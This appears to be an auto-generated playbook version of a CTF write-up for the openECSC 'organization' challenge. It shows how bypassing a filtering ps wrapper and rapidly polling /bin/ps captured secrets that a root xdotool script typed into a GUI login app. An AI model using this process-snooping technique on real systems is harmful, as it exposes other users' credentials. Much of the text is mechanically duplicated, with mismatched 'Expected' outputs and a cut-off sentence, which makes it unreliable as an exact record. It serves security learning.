# organization

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5A30CB5BD1B4A019`
> Repository: ZebaLive/ctf-writeups
> Original path: docs/2025/openecsc/misc/organization/writeup.md
> Source: https://github.com/ZebaLive/ctf-writeups/blob/dbf15d82f8ec91bab6a2e1198691d8cfe38a7516/docs/2025/openecsc/misc/organization/writeup.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

This challenge presents a classic Linux privilege escalation scenario where wrapper scripts filter process listings to hide sensitive information. By discovering the actual ps binary at /bin/ps (bypassing the wrapper at /usr/local/bin/ps), I revealed hidden processes including an Xvfb X server running on display :99 and a sys_maintenance script executing as root. Through rapid process monitoring, I captured xdotool commands that were being used to automate password entry into a GUI application, revealing the flag directly in the command arguments.

## Concept

Reproduce the documented solution for organization and recover the flag.

## Objective

Reproduce the documented solution for organization and recover the flag.

## Prerequisites

- SSH with ncat SSL proxy for remote access Standard Unix utilities (ps, find, grep, xdotool, xwd) Bash for process monitoring and rapid polling Python 3 for testing and automation

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 10/10 snippets parsed; none executed.

## Indicators

- Initial Reconnaissance
- The First Clue: Hidden Processes
- Discovering the Wrapper Scripts
- Discovering the Wrapper Scripts (command 2)

## Tools

python, strings, file

## Phases

### recon: Initial Reconnaissance

After SSH'ing into the system as user user (password: , I began standard enumeration: No sudo access → Need to find another vector.

```bash
ssh -o "ProxyCommand=ncat --ssl 20835921-6d62-400c-92f8-2f639b7a4bd6.openec.sc 31337" user@localhost
# Password: user

id
# uid=1000(user) gid=1000(user) groups=1000(user)

sudo -l
# [sudo] password for user:
# Sorry, user user may not run sudo on organization.
```

### analysis: The First Clue: Hidden Processes

Running ps aux showed a fairly standard process list: Interesting observations: A script /opt/sys_maintenance running as root An Xvfb virtual X server on display :99 But something felt... filtered

```bash
ps aux
# root         15  0.0  0.0   4308  3116 ?        S    20:41   0:00 /bin/bash /opt/sys_maintenance
# root         16  0.6  0.1 229168 71772 ?        S    20:41   0:02 /usr/bin/Xvfb :99 -screen 0 1024x768x24 -ac -nolisten
```

**Expected:** showed a fairly standard process list: Interesting observations: A script /opt/sys_maintenance running as root An Xvfb virtual X server on display :99 But something felt.

### recon: Discovering the Wrapper Scripts

Checking the PATH revealed something suspicious: Wait: /usr/local/bin appears THREE times at the beginning! That's unusual. Investigating /usr/local/bin: Three wrapper scripts! Let me examine them: BINGO! The wrapper is filtering out processes matching: system-monitor Xvfb.*:99 xdotool.*:99 The filtering specifically mentions xdotool — a tool for automating X11 GUI interactions!

```bash
echo $PATH
# /usr/local/bin:/usr/local/bin:/usr/local/bin:/usr/bin:/bin:/usr/local/games:/usr/games
```

**Expected:** revealed something suspicious: Wait: /usr/local/bin appears THREE times at the beginning! That's unusual.

### recon: Discovering the Wrapper Scripts (command 2)

Checking the PATH revealed something suspicious: Wait: /usr/local/bin appears THREE times at the beginning! That's unusual. Investigating /usr/local/bin: Three wrapper scripts! Let me examine them: BINGO! The wrapper is filtering out processes matching: system-monitor Xvfb.*:99 xdotool.*:99 The filtering specifically mentions xdotool — a tool for automating X11 GUI interactions!

```bash
ls -la /usr/local/bin
# -rwxr-xr-x. 1 root root 387 Oct  3 20:41 pgrep
# -rwxr-xr-x. 1 root root 188 Oct  3 20:41 ps
# -rwxr-xr-x. 1 root root 126 Oct  3 20:41 top
```

**Expected:** revealed something suspicious: Wait: /usr/local/bin appears THREE times at the beginning! That's unusual.

### recon: Discovering the Wrapper Scripts (command 3)

Checking the PATH revealed something suspicious: Wait: /usr/local/bin appears THREE times at the beginning! That's unusual. Investigating /usr/local/bin: Three wrapper scripts! Let me examine them: BINGO! The wrapper is filtering out processes matching: system-monitor Xvfb.*:99 xdotool.*:99 The filtering specifically mentions xdotool — a tool for automating X11 GUI interactions!

```bash
cat /usr/local/bin/ps
```

**Expected:** revealed something suspicious: Wait: /usr/local/bin appears THREE times at the beginning! That's unusual.

### exploitation: Bypassing the Wrapper

Simple bypass: Use the real ps binary directly: Now I could see everything: New discoveries: password_app.py running as root with a GUI (likely using Xvfb) The sys_maintenance script is probably automating something with xdotool Everything's running on the virtual display :99

```bash
/bin/ps aux
```

**Expected:** root         15  0.0  0.0   4308  3116 ?        S    20:41   0:00 /bin/bash /opt/sys_maintenance
root         16  0.6  0.1 229168 71772 ?        S    20:41   0:02 /usr/bin/Xvfb :99 -screen 0 1024x768x24 -ac -nolisten 
root        449  4.0  0.0  39804 21460 ?        Sl   20:47   0:00 python3 /opt/password_app.py

### analysis: Investigating the X Server

I tried various approaches to extract information from the X server: A fullscreen window exists! I captured a screenshot: But without tools to analyze the XWD file (no convert, strings, etc.), extracting the flag from the screenshot wasn't feasible.

```bash
export DISPLAY=:99

# Find windows
xdotool search --onlyvisible --class ""
# 1293

# Get window info
xdotool getwindowgeometry 1293
# Window 1293
#   Position: 0,0 (screen: 0)
#   Geometry: 1024x768
```

### analysis: Investigating the X Server (command 2)

I tried various approaches to extract information from the X server: A fullscreen window exists! I captured a screenshot: But without tools to analyze the XWD file (no convert, strings, etc.), extracting the flag from the screenshot wasn't feasible.

```bash
xwd -root -out /tmp/screenshot.xwd
```

### analysis: The Breakthrough: Real-Time Process Monitoring

Then I had a realization: If sys_maintenance is using xdotool to automate something, maybe I can catch it in action! The wrapper script filters xdotool from ps output, but I can use /bin/ps with rapid polling: First catch: Interesting! It's clicking on a window named "Secure Login System". Let me keep monitoring... Second catch — THE MONEY SHOT: 🎉 FLAG CAPTURED! The sys_maintenance script was using xdotool type to automatically enter the flag into the password application, and I caught it mid-ex

```bash
while true; do
    /bin/ps auxww 2>/dev/null | grep "xdotool" | grep -v grep
    sleep 0.1
done
```

**Expected:** root       1340  0.0  0.0   7736  3708 ?        S    20:59   0:00 xdotool key Return
root       1597  0.0  0.0   7736  3792 ?        S    20:59   0:00 xdotool search --name Secure Login System mousemove --window %1 250 120 click 1

### analysis: The Breakthrough: Real-Time Process Monitoring (command 2)

Then I had a realization: If sys_maintenance is using xdotool to automate something, maybe I can catch it in action! The wrapper script filters xdotool from ps output, but I can use /bin/ps with rapid polling: First catch: Interesting! It's clicking on a window named "Secure Login System". Let me keep monitoring... Second catch — THE MONEY SHOT: 🎉 FLAG CAPTURED! The sys_maintenance script was using xdotool type to automatically enter the flag into the password application, and I caught it mid-ex

```bash
while true; do
    /bin/ps auxww 2>/dev/null | grep "xdotool" | grep -v grep
    sleep 0.05  # Even faster polling
done
```

**Expected:** root       1340  0.0  0.0   7736  3708 ?        S    20:59   0:00 xdotool key Return
root       1597  0.0  0.0   7736  3792 ?        S    20:59   0:00 xdotool search --name Secure Login System mousemove --window %1 250 120 click 1

### analysis: The Breakthrough: Real-Time Process Monitoring (command 3)

Then I had a realization: If sys_maintenance is using xdotool to automate something, maybe I can catch it in action! The wrapper script filters xdotool from ps output, but I can use /bin/ps with rapid polling: First catch: Interesting! It's clicking on a window named "Secure Login System". Let me keep monitoring... Second catch — THE MONEY SHOT: 🎉 FLAG CAPTURED! The sys_maintenance script was using xdotool type to automatically enter the flag into the password application, and I caught it mid-ex

Documented artifact:
root       1638  0.0  0.0   8112  3740 ?        S    20:59   0:00 xdotool type 
root       1974  0.0  0.0   7736  3892 ?        S    20:59   0:00 xdotool search --name Secure Login System mousemove --window %1 250 120 click 1
root       2016  0.0  0.0   8112  3628 ?        S    20:59   0:00 xdotool type

**Expected:** root       1340  0.0  0.0   7736  3708 ?        S    20:59   0:00 xdotool key Return
root       1597  0.0  0.0   7736  3792 ?        S    20:59   0:00 xdotool search --name Secure Login System mousemove --window %1 250 120 click 1

## Source

- Repository: `ZebaLive/ctf-writeups`
- Path: `docs/2025/openecsc/misc/organization/writeup.md`
- Commit: `dbf15d82f8ec91bab6a2e1198691d8cfe38a7516`
- URL: https://github.com/ZebaLive/ctf-writeups/blob/dbf15d82f8ec91bab6a2e1198691d8cfe38a7516/docs/2025/openecsc/misc/organization/writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
